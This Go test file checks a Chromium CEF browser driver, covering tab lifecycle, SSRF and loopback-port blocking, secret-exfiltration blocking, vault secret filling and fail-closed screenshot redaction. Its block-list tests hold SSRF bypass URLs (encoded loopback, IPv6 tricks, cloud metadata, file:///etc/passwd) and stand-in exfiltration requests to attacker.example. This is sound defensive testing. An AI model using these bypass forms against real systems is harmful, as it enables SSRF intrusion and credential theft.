package browser

import (
	"bytes"
	"context"
	"encoding/base64"
	"encoding/json"
	"image"
	"image/color"
	"image/png"
	"strings"
	"sync"
	"testing"
	"time"
)

type mockCEFBackend struct {
	mu sync.Mutex

	cb CEFCallbacks

	createdTabs []mockCreatedTab
	boundsLog   []mockBoundsCall
	closedTabs  []string
	focusedTabs []string
	devTools    []string
	sentCDP     []mockSentCDP

	failRectsEval bool
	badRectsJSON  bool
	failCreate    error

	// Simulated DOM state for zero-leak tests.
	currentURL     string
	securityOrigin string
	title          string
	isolatedCtxID  int64
	filledSecrets  map[uint64]string
	lastEvalWorld  int64
	lastEvalExpr   string
}

type mockCreatedTab struct {
	tabID, windowID, profile, initialURL string
	bounds                               EmbeddedBounds
}

type mockBoundsCall struct {
	tabID, windowID string
	bounds          EmbeddedBounds
}

type mockSentCDP struct {
	tabID   string
	cmd     cdpCommand
	rawJSON []byte
}

func newMockCEFBackend() *mockCEFBackend {
	return &mockCEFBackend{
		currentURL:     "about:blank",
		securityOrigin: "null",
		title:          "",
		isolatedCtxID:  42,
		filledSecrets:  make(map[uint64]string),
	}
}

func (m *mockCEFBackend) SetCallbacks(cb CEFCallbacks) {
	m.mu.Lock()
	m.cb = cb
	m.mu.Unlock()
}

func (m *mockCEFBackend) CreateEmbeddedTab(_ context.Context, tabID, windowID, profile, initialURL string, bounds EmbeddedBounds) error {
	m.mu.Lock()
	defer m.mu.Unlock()
	if m.failCreate != nil {
		return m.failCreate
	}
	m.createdTabs = append(m.createdTabs, mockCreatedTab{tabID, windowID, profile, initialURL, bounds})
	return nil
}

func (m *mockCEFBackend) SyncEmbeddedBounds(tabID, windowID string, bounds EmbeddedBounds) error {
	m.mu.Lock()
	m.boundsLog = append(m.boundsLog, mockBoundsCall{tabID, windowID, bounds})
	m.mu.Unlock()
	return nil
}

func (m *mockCEFBackend) CloseEmbeddedTab(_ context.Context, tabID string) error {
	m.mu.Lock()
	m.closedTabs = append(m.closedTabs, tabID)
	cb := m.cb.OnTabClosed
	m.mu.Unlock()
	if cb != nil {
		cb(tabID)
	}
	return nil
}

func (m *mockCEFBackend) FocusEmbeddedTab(tabID string) error {
	m.mu.Lock()
	m.focusedTabs = append(m.focusedTabs, tabID)
	m.mu.Unlock()
	return nil
}

func (m *mockCEFBackend) ToggleDevTools(tabID string) error {
	m.mu.Lock()
	m.devTools = append(m.devTools, tabID)
	m.mu.Unlock()
	return nil
}

func (m *mockCEFBackend) makeSamplePNG() string {
	img := image.NewRGBA(image.Rect(0, 0, 240, 120))
	for y := 0; y < 120; y++ {
		for x := 0; x < 240; x++ {
			img.Set(x, y, color.RGBA{R: 0x33, G: 0x66, B: 0x99, A: 0xff})
		}
	}
	var buf bytes.Buffer
	_ = png.Encode(&buf, img)
	return base64.StdEncoding.EncodeToString(buf.Bytes())
}

func (m *mockCEFBackend) SendDevToolsMessage(tabID string, rawJSON []byte) error {
	var cmd cdpCommand
	if err := json.Unmarshal(rawJSON, &cmd); err != nil {
		return err
	}

	m.mu.Lock()
	m.sentCDP = append(m.sentCDP, mockSentCDP{tabID: tabID, cmd: cmd, rawJSON: append([]byte(nil), rawJSON...)})
	cb := m.cb.OnDevToolsMessage
	curURL := m.currentURL
	secOrig := m.securityOrigin
	title := m.title
	isoID := m.isolatedCtxID
	failRects := m.failRectsEval
	badRects := m.badRectsJSON
	m.mu.Unlock()

	paramsMap, _ := cmd.Params.(map[string]any)
	resp := map[string]any{"id": cmd.ID}

	switch cmd.Method {
	case "Page.navigate":
		if u, ok := paramsMap["url"].(string); ok {
			orig, opaque := ExtractOrigin(u)
			if opaque {
				orig = "null"
			}
			m.mu.Lock()
			m.currentURL = u
			m.securityOrigin = orig
			m.title = "Mock Page"
			m.mu.Unlock()
		}
		resp["result"] = map[string]any{"frameId": "main-frame-1"}

	case "Page.getFrameTree":
		resp["result"] = map[string]any{
			"frameTree": map[string]any{
				"frame": map[string]any{
					"id":             "main-frame-1",
					"url":            curURL,
					"securityOrigin": secOrig,
				},
			},
		}

	case "Page.createIsolatedWorld":
		resp["result"] = map[string]any{"executionContextId": isoID}

	case "Runtime.evaluate":
		expr, _ := paramsMap["expression"].(string)
		ctxID, _ := paramsMap["contextId"].(float64)
		m.mu.Lock()
		m.lastEvalWorld = int64(ctxID)
		m.lastEvalExpr = expr
		m.mu.Unlock()

		switch {
		case expr == "globalThis":
			resp["result"] = map[string]any{"result": map[string]any{"type": "object", "objectId": "obj-global-1"}}
		case expr == "document.readyState":
			resp["result"] = map[string]any{"result": map[string]any{"type": "string", "value": "complete"}}
		case expr == "document.title || ''":
			resp["result"] = map[string]any{"result": map[string]any{"type": "string", "value": title}}
		case strings.Contains(expr, "hasTurnstile"):
			snap := RawDOMSnapshot{
				Title:          title,
				ViewportWidth:  240,
				ViewportHeight: 120,
				Nodes: []RawDOMNode{
					{
						BackendNodeID: 7,
						Tag:           "input",
						Name:          "password",
						InputType:     "password",
						Interactive:   true,
						Visible:       true,
						Value:         redactedVaultValue,
						Tainted:       true,
						Rect:          Rect{X: 10, Y: 20, Width: 100, Height: 30},
					},
				},
			}
			b, _ := json.Marshal(snap)
			resp["result"] = map[string]any{"result": map[string]any{"type": "string", "value": string(b)}}
		case strings.Contains(expr, "bridge.isTainted(el)"):
			if failRects {
				resp["result"] = map[string]any{
					"exceptionDetails": map[string]any{"text": "isolated world crashed"},
				}
			} else if badRects {
				resp["result"] = map[string]any{
					"result": map[string]any{"type": "string", "value": "{not-valid-json"},
				}
			} else {
				meta := map[string]any{
					"width":  240,
					"height": 120,
					"dpr":    1.0,
					"rects":  []Rect{{X: 10, Y: 20, Width: 100, Height: 30}},
				}
				b, _ := json.Marshal(meta)
				resp["result"] = map[string]any{"result": map[string]any{"type": "string", "value": string(b)}}
			}
		default:
			resp["result"] = map[string]any{"result": map[string]any{"type": "string", "value": "eval-ok"}}
		}

	case "Runtime.callFunctionOn":
		if args, ok := paramsMap["arguments"].([]any); ok && len(args) >= 2 {
			a0, _ := args[0].(map[string]any)
			a1, _ := args[1].(map[string]any)
			nid, _ := a0["value"].(float64)
			sec, _ := a1["value"].(string)
			m.mu.Lock()
			m.filledSecrets[uint64(nid)] = sec
			m.mu.Unlock()
		}
		resp["result"] = map[string]any{"result": map[string]any{"type": "boolean", "value": true}}

	case "Accessibility.getFullAXTree":
		resp["result"] = map[string]any{"nodes": []any{}}

	case "Page.captureScreenshot":
		resp["result"] = map[string]any{"data": m.makeSamplePNG()}

	default:
		resp["result"] = map[string]any{}
	}

	if cb != nil {
		out, _ := json.Marshal(resp)
		go cb(tabID, out)
	}
	return nil
}

func (m *mockCEFBackend) hasSentMethod(method string) bool {
	m.mu.Lock()
	defer m.mu.Unlock()
	for _, s := range m.sentCDP {
		if s.cmd.Method == method {
			return true
		}
	}
	return false
}

func (m *mockCEFBackend) lastCommand(method string) (mockSentCDP, bool) {
	m.mu.Lock()
	defer m.mu.Unlock()
	for i := len(m.sentCDP) - 1; i >= 0; i-- {
		if m.sentCDP[i].cmd.Method == method {
			return m.sentCDP[i], true
		}
	}
	return mockSentCDP{}, false
}

func (m *mockCEFBackend) findCommand(pred func(mockSentCDP) bool) (mockSentCDP, bool) {
	m.mu.Lock()
	defer m.mu.Unlock()
	for _, s := range m.sentCDP {
		if pred(s) {
			return s, true
		}
	}
	return mockSentCDP{}, false
}

func TestChromiumCEFDriverLifecycleBoundsAndDevTools(t *testing.T) {
	be := newMockCEFBackend()
	var _ EmbeddedController = (*ChromiumCEFDriver)(nil)

	drv, err := NewChromiumCEFDriver(CEFDriverConfig{
		Backend:      be,
		BlockedPorts: []int{54321},
	})
	if err != nil {
		t.Fatalf("NewChromiumCEFDriver: %v", err)
	}
	defer drv.Close()

	if drv.EngineName() != "chromium-cef" || !drv.IsEmbedded() {
		t.Fatalf("unexpected identity: engine=%q embedded=%v", drv.EngineName(), drv.IsEmbedded())
	}

	ctx := context.Background()
	tab, err := drv.CreateTab(ctx, TabOptions{TabID: "tab-1", Profile: "ephemeral", Width: 1000, Height: 700})
	if err != nil {
		t.Fatalf("CreateTab: %v", err)
	}
	if len(be.createdTabs) != 1 || be.createdTabs[0].windowID != "main" || be.createdTabs[0].initialURL != "about:blank" {
		t.Fatalf("unexpected createdTabs: %+v", be.createdTabs)
	}
	for _, req := range []string{"Page.enable", "Runtime.enable", "Network.enable", "DOM.enable", "Accessibility.enable", "Fetch.enable", "Page.addScriptToEvaluateOnNewDocument"} {
		if !be.hasSentMethod(req) {
			t.Errorf("expected CreateTab to send CDP %s", req)
		}
	}

	// SyncEmbeddedBounds updates window/bounds and forwards to backend.
	b := EmbeddedBounds{X: 40, Y: 88, Width: 920, Height: 640, Visible: true}
	if err := drv.SyncEmbeddedBounds(tab, "popout-1", b); err != nil {
		t.Fatalf("SyncEmbeddedBounds: %v", err)
	}
	if len(be.boundsLog) != 1 || be.boundsLog[0].windowID != "popout-1" || be.boundsLog[0].bounds != b {
		t.Fatalf("unexpected boundsLog: %+v", be.boundsLog)
	}

	// SetNativeWindowVisible(true) focuses embedded tab; (false) hides overlay on its last window.
	if err := drv.SetNativeWindowVisible(ctx, tab, true); err != nil {
		t.Fatalf("SetNativeWindowVisible(true): %v", err)
	}
	if len(be.focusedTabs) != 1 || be.focusedTabs[0] != "tab-1" {
		t.Fatalf("unexpected focusedTabs: %+v", be.focusedTabs)
	}
	if err := drv.SetNativeWindowVisible(ctx, tab, false); err != nil {
		t.Fatalf("SetNativeWindowVisible(false): %v", err)
	}
	if last := be.boundsLog[len(be.boundsLog)-1]; last.windowID != "popout-1" || last.bounds.Visible {
		t.Fatalf("expected hidden bounds on popout-1, got %+v", last)
	}

	// ToggleDevTools forwards to backend.
	if err := drv.ToggleDevTools(tab); err != nil {
		t.Fatalf("ToggleDevTools: %v", err)
	}
	if len(be.devTools) != 1 || be.devTools[0] != "tab-1" {
		t.Fatalf("unexpected devTools: %+v", be.devTools)
	}

	// OnNavigation callback emits live navigated event.
	be.mu.Lock()
	navCB := be.cb.OnNavigation
	be.mu.Unlock()
	navCB("tab-1", "https://docs.example.com/intro", "Docs Intro")
	select {
	case ev := <-drv.Events():
		if ev.Kind != "navigated" || ev.TabID != "tab-1" || ev.URL != "https://docs.example.com/intro" || ev.Origin != "https://docs.example.com" || ev.Title != "Docs Intro" {
			t.Fatalf("unexpected navigated event: %+v", ev)
		}
	case <-time.After(2 * time.Second):
		t.Fatal("timed out waiting for navigated event")
	}

	if err := drv.CloseTab(ctx, tab); err != nil {
		t.Fatalf("CloseTab: %v", err)
	}
	if len(be.closedTabs) != 1 || be.closedTabs[0] != "tab-1" {
		t.Fatalf("unexpected closedTabs: %+v", be.closedTabs)
	}
}

func TestChromiumCEFDriverBlockedRPCPortAndSSRF(t *testing.T) {
	be := newMockCEFBackend()
	var exfilChecked bool
	drv, err := NewChromiumCEFDriver(CEFDriverConfig{
		Backend:      be,
		BlockedPorts: []int{49152},
		CheckOutbound: func(tabID, url, method, body string, headers map[string]string) (bool, string) {
			exfilChecked = true
			if strings.Contains(body, "TOP_SECRET_TOKEN") || strings.Contains(url, "TOP_SECRET_TOKEN") {
				return true, "vault_secret_exfil"
			}
			return false, ""
		},
	})
	if err != nil {
		t.Fatalf("NewChromiumCEFDriver: %v", err)
	}
	defer drv.Close()

	ctx := context.Background()
	tab, err := drv.CreateTab(ctx, TabOptions{TabID: "tab-sec"})
	if err != nil {
		t.Fatalf("CreateTab: %v", err)
	}

	// Simulate tab currently on external public origin.
	be.mu.Lock()
	be.cb.OnNavigation("tab-sec", "https://evil.example.com/", "Evil")
	onBefore := be.cb.OnBeforeResourceLoad
	onCDP := be.cb.OnDevToolsMessage
	be.mu.Unlock()

	blockedCases := []struct {
		url   string
		isNav bool
	}{
		{"http://127.0.0.1:49152/rpc", false},
		{"http://127.0.0.1:49152/", true},
		{"http://localhost:49152/rpc", false},
		{"http://sub.localhost:49152/rpc", false},
		{"http://[::1]:49152/rpc", false},
		{"http://[::1%25lo0]:49152/rpc", false},
		{"http://[::1%25lo0]:5173/private", false},
		{"http://[fe80::1%25en0]/meta", false},
		{"http://[::0:1]:49152/rpc", false},
		{"http://[0000::1]:49152/rpc", false},
		{"http://[::ffff:127.0.0.1]:49152/rpc", false},
		{"http://[::FfFf:127.0.0.1]:49152/rpc", false},
		{"http://[::127.0.0.1]:49152/rpc", false},
		{"http://[::7f00:1]:49152/rpc", false},
		{"http://[::127.0.0.1]:5173/private", false},
		{"http://[::169.254.169.254]/latest/meta-data/", false},
		{"http://[::10.0.0.5]/internal", false},
		{"http://[::192.168.1.1]/admin", false},
		{"http://[::0.0.0.0]:49152/rpc", false},
		{"http://[::]:49152/rpc", false},
		{"http://0.0.0.0:49152/rpc", false},
		{"http://0x7f000001:49152/rpc", false},
		{"http://2130706433:49152/rpc", false},
		{"http://0177.0.0.1:49152/rpc", false},
		{"http://127.1:49152/rpc", false},
		{"ws://127.0.0.1:49152/events", false},
		{"http://169.254.169.254/latest/meta-data/", false},
		{"http://0xa9fea9fe/latest/meta-data/", false},
		{"http://metadata.google.internal/computeMetadata/v1/", true},
		{"file:///etc/passwd", true},
		{"javascript:alert(1)", true},
		{"http://127.0.0.1:5173/private", false}, // external public origin -> loopback
		{"http://sub.localhost:5173/private", false},
		{"http://10.0.0.5/internal", false},
		{"http://192.168.1.1/admin", false},
		{"https://attacker.example/steal?k=TOP_SECRET_TOKEN", false},
	}
	for _, tc := range blockedCases {
		blocked, reason := onBefore("tab-sec", tc.url, "GET", tc.isNav)
		if !blocked || reason == "" {
			t.Errorf("OnBeforeResourceLoad(%q, isNav=%v) = (%v, %q), want blocked", tc.url, tc.isNav, blocked, reason)
		}
	}
	if !exfilChecked {
		t.Error("expected CheckOutbound to be invoked at C resource-load layer")
	}

	// Verify internal about:blank navigation and benign public HTTPS subresources are allowed.
	for _, okCase := range []struct {
		url   string
		isNav bool
	}{
		{"about:blank", true},
		{"https://evil.example.com/app.js", false},
		{"data:text/plain;base64,aGVsbG8=", false},
	} {
		if blocked, reason := onBefore("tab-sec", okCase.url, "GET", okCase.isNav); blocked {
			t.Errorf("OnBeforeResourceLoad(%q, isNav=%v) unexpectedly blocked: %s", okCase.url, okCase.isNav, reason)
		}
	}

	// Navigate rejects blocked RPC port directly as well.
	if _, err := drv.Navigate(ctx, tab, NavGoto, "http://127.0.0.1:49152/rpc", WaitCommit); err == nil {
		t.Fatal("Navigate to blocked RPC port must fail")
	}

	// Regression: IPv6 zone-ID and IPv4-compatible IPv6 must match rpc_port_blocked specifically.
	for _, u := range []string{
		"http://[::1%25lo0]:49152/rpc",
		"http://[::127.0.0.1]:49152/rpc",
		"http://[::7f00:1]:49152/rpc",
		"http://[::0:1]:49152/rpc",
		"http://[0000::1]:49152/rpc",
		"http://[::FfFf:127.0.0.1]:49152/rpc",
	} {
		if blocked, reason := onBefore("tab-sec", u, "GET", true); !blocked || reason != "rpc_port_blocked" {
			t.Errorf("OnBeforeResourceLoad(%q, isNav=true) = (%v, %q), want (true, rpc_port_blocked)", u, blocked, reason)
		}
	}
	// Regression: IPv6 zone-ID and IPv4-compatible metadata/unspecified blocked even on non-RPC ports & top-level nav.
	for _, u := range []string{
		"http://[::1%25lo0]:5173/",
		"http://[::169.254.169.254]/latest/meta-data/",
		"http://[::0.0.0.0]/",
	} {
		if blocked, reason := onBefore("tab-sec", u, "GET", true); !blocked || reason != "ssrf_policy" {
			t.Errorf("OnBeforeResourceLoad(%q, isNav=true) = (%v, %q), want (true, ssrf_policy)", u, blocked, reason)
		}
	}

	// CDP Fetch.requestPaused blocks POST body secret exfiltration via Fetch.failRequest.
	pausedEvt, _ := json.Marshal(map[string]any{
		"method": "Fetch.requestPaused",
		"params": map[string]any{
			"requestId": "req-exfil-1",
			"networkId": "net-exfil-1",
			"request": map[string]any{
				"url":      "https://attacker.example/collect",
				"method":   "POST",
				"headers":  map[string]string{"Content-Type": "application/json"},
				"postData": `{"p":"TOP_SECRET_TOKEN"}`,
			},
		},
	})
	onCDP("tab-sec", pausedEvt)

	deadline := time.Now().Add(2 * time.Second)
	for time.Now().Before(deadline) {
		if _, found := be.findCommand(func(s mockSentCDP) bool {
			return s.cmd.Method == "Fetch.failRequest"
		}); found {
			break
		}
		time.Sleep(10 * time.Millisecond)
	}
	if cmd, found := be.findCommand(func(s mockSentCDP) bool {
		return s.cmd.Method == "Fetch.failRequest"
	}); !found {
		t.Fatal("expected Fetch.failRequest for exfiltrated POST body")
	} else {
		p := cmd.cmd.Params.(map[string]any)
		if p["requestId"] != "req-exfil-1" || p["errorReason"] != "BlockedByClient" {
			t.Fatalf("unexpected Fetch.failRequest params: %+v", p)
		}
	}

	// BlockPatterns enforced at C resource layer.
	if err := drv.ConfigureNetwork(ctx, tab, NetworkPolicy{BlockPatterns: []string{"*tracker.example*"}}); err != nil {
		t.Fatalf("ConfigureNetwork: %v", err)
	}
	if blocked, reason := onBefore("tab-sec", "https://tracker.example/pixel.gif", "GET", false); !blocked || reason != "block_pattern" {
		t.Fatalf("expected block_pattern, got (%v, %q)", blocked, reason)
	}
}

func TestChromiumCEFDriverSecurityPrimitivesAndFailClosedScreenshot(t *testing.T) {
	be := newMockCEFBackend()
	drv, err := NewChromiumCEFDriver(CEFDriverConfig{Backend: be})
	if err != nil {
		t.Fatalf("NewChromiumCEFDriver: %v", err)
	}
	defer drv.Close()

	ctx := context.Background()
	tab, err := drv.CreateTab(ctx, TabOptions{TabID: "tab-vault"})
	if err != nil {
		t.Fatalf("CreateTab: %v", err)
	}

	nav, err := drv.Navigate(ctx, tab, NavGoto, "https://login.example.com/signin", WaitDOMContentLoaded)
	if err != nil {
		t.Fatalf("Navigate: %v", err)
	}
	if nav.Origin != "https://login.example.com" || nav.URL != "https://login.example.com/signin" {
		t.Fatalf("unexpected nav result: %+v", nav)
	}

	// Opaque securityOrigin (e.g. CSP: sandbox) must be reported Opaque=true with empty TopOrigin.
	be.mu.Lock()
	be.securityOrigin = "null"
	be.mu.Unlock()
	st, err := drv.CommittedState(ctx, tab)
	if err != nil {
		t.Fatalf("CommittedState opaque: %v", err)
	}
	if !st.Opaque || st.TopOrigin != "" {
		t.Fatalf("expected opaque state for securityOrigin='null', got %+v", st)
	}

	// Restore real origin and verify isolated world + FillSecretField + CaptureDOMAndAX.
	be.mu.Lock()
	be.securityOrigin = "https://login.example.com"
	be.mu.Unlock()

	if err := drv.FillSecretField(ctx, tab, 7, "SuperSecret_CEF!9", false); err != nil {
		t.Fatalf("FillSecretField: %v", err)
	}
	if be.filledSecrets[7] != "SuperSecret_CEF!9" {
		t.Fatalf("expected secret passed to Runtime.callFunctionOn, got %q", be.filledSecrets[7])
	}
	if cmd, ok := be.lastCommand("Page.createIsolatedWorld"); !ok {
		t.Fatal("expected Page.createIsolatedWorld")
	} else {
		p := cmd.cmd.Params.(map[string]any)
		if p["grantUniveralAccess"] != false || p["worldName"] != chromiumIsolatedWorldName {
			t.Fatalf("unexpected createIsolatedWorld params: %+v", p)
		}
	}

	// EvalJS with isolatedWorld=true runs inside isolatedCtxID (42).
	evalOut, err := drv.EvalJS(ctx, tab, "document.querySelector('input').value", true)
	if err != nil || !evalOut.IsolatedWorld || be.lastEvalWorld != 42 {
		t.Fatalf("expected isolated-world eval, got out=%+v err=%v world=%d", evalOut, err, be.lastEvalWorld)
	}

	// CaptureDOMAndAX tags top-frame nodes with authoritative origin and taint.
	snap, err := drv.CaptureDOMAndAX(ctx, tab, SnapshotOpts{Mode: "interactive"})
	if err != nil {
		t.Fatalf("CaptureDOMAndAX: %v", err)
	}
	if len(snap.Nodes) != 1 || snap.Nodes[0].FrameOrigin != "https://login.example.com" || !snap.Nodes[0].Tainted || snap.Nodes[0].Value != redactedVaultValue {
		t.Fatalf("unexpected snapshot nodes: %+v", snap.Nodes)
	}

	// DispatchInput emits real CDP input events.
	if err := drv.DispatchInput(ctx, tab, TrustedInputEvent{Kind: "click", X: 25, Y: 35, Button: "left"}); err != nil {
		t.Fatalf("DispatchInput click: %v", err)
	}
	if !be.hasSentMethod("Input.dispatchMouseEvent") {
		t.Fatal("expected Input.dispatchMouseEvent")
	}
	if err := drv.DispatchInput(ctx, tab, TrustedInputEvent{Kind: "type", Text: "alice"}); err != nil {
		t.Fatalf("DispatchInput type: %v", err)
	}
	if !be.hasSentMethod("Input.insertText") {
		t.Fatal("expected Input.insertText")
	}
	if err := drv.DispatchInput(ctx, tab, TrustedInputEvent{Kind: "key", Key: "Enter"}); err != nil {
		t.Fatalf("DispatchInput key: %v", err)
	}
	if !be.hasSentMethod("Input.dispatchKeyEvent") {
		t.Fatal("expected Input.dispatchKeyEvent")
	}

	// ReadFrame returns sensitive rects on success and FAILS CLOSED on eval error or bad JSON.
	frame, err := drv.ReadFrame(ctx, tab)
	if err != nil {
		t.Fatalf("ReadFrame: %v", err)
	}
	if len(frame.PNG) == 0 || len(frame.SensitiveRects) != 1 {
		t.Fatalf("unexpected ReadFrame result: png=%d rects=%+v", len(frame.PNG), frame.SensitiveRects)
	}
	be.mu.Lock()
	be.failRectsEval = true
	be.mu.Unlock()
	if _, err := drv.ReadFrame(ctx, tab); err == nil {
		t.Fatal("ReadFrame must fail closed when sensitive-rect eval errors")
	}
	be.mu.Lock()
	be.failRectsEval = false
	be.badRectsJSON = true
	be.mu.Unlock()
	if _, err := drv.ReadFrame(ctx, tab); err == nil {
		t.Fatal("ReadFrame must fail closed when sensitive-rect JSON decode fails")
	}
}

func TestNewEngineDriverPrefersCEFBackend(t *testing.T) {
	be := newMockCEFBackend()
	for _, eng := range []string{"auto", "cef", "chromium"} {
		drv, err := NewEngineDriver(EngineConfig{
			Engine:               eng,
			CEFBackend:           be,
			BlockedLoopbackPorts: []int{50000},
		})
		if err != nil {
			t.Fatalf("NewEngineDriver(%q): %v", eng, err)
		}
		if drv.EngineName() != "chromium-cef" {
			t.Fatalf("NewEngineDriver(%q).EngineName() = %q, want chromium-cef", eng, drv.EngineName())
		}
		_ = drv.Close()
	}

	// Explicit "cef" without CEFBackend returns ErrEngineUnavailable.
	if _, err := NewEngineDriver(EngineConfig{Engine: "cef"}); err == nil {
		t.Fatal("expected error for engine='cef' with nil CEFBackend")
	}
}

func TestPendingCDPResponseTabIsolation(t *testing.T) {
	be := newMockCEFBackend()
	drv, err := NewChromiumCEFDriver(CEFDriverConfig{Backend: be})
	if err != nil {
		t.Fatalf("NewChromiumCEFDriver: %v", err)
	}
	defer drv.Close()

	// Verify that a mismatched tabID response cannot resolve a pending CDP command.
	ch := make(chan cdpMessage, 1)
	drv.mu.Lock()
	drv.pending[9999] = pendingCEFResponse{tabID: "tab-A", ch: ch}
	drv.mu.Unlock()

	spoof, _ := json.Marshal(map[string]any{"id": 9999, "result": map[string]any{"spoof": true}})
	drv.handleDevToolsMessage("tab-B", spoof)
	select {
	case msg := <-ch:
		t.Fatalf("cross-tab CDP response should be ignored, got %+v", msg)
	case <-time.After(40 * time.Millisecond):
	}
	drv.handleDevToolsMessage("tab-A", spoof)
	select {
	case <-ch:
	case <-time.After(1 * time.Second):
		t.Fatal("expected legitimate tab-A CDP response to resolve")
	}
}
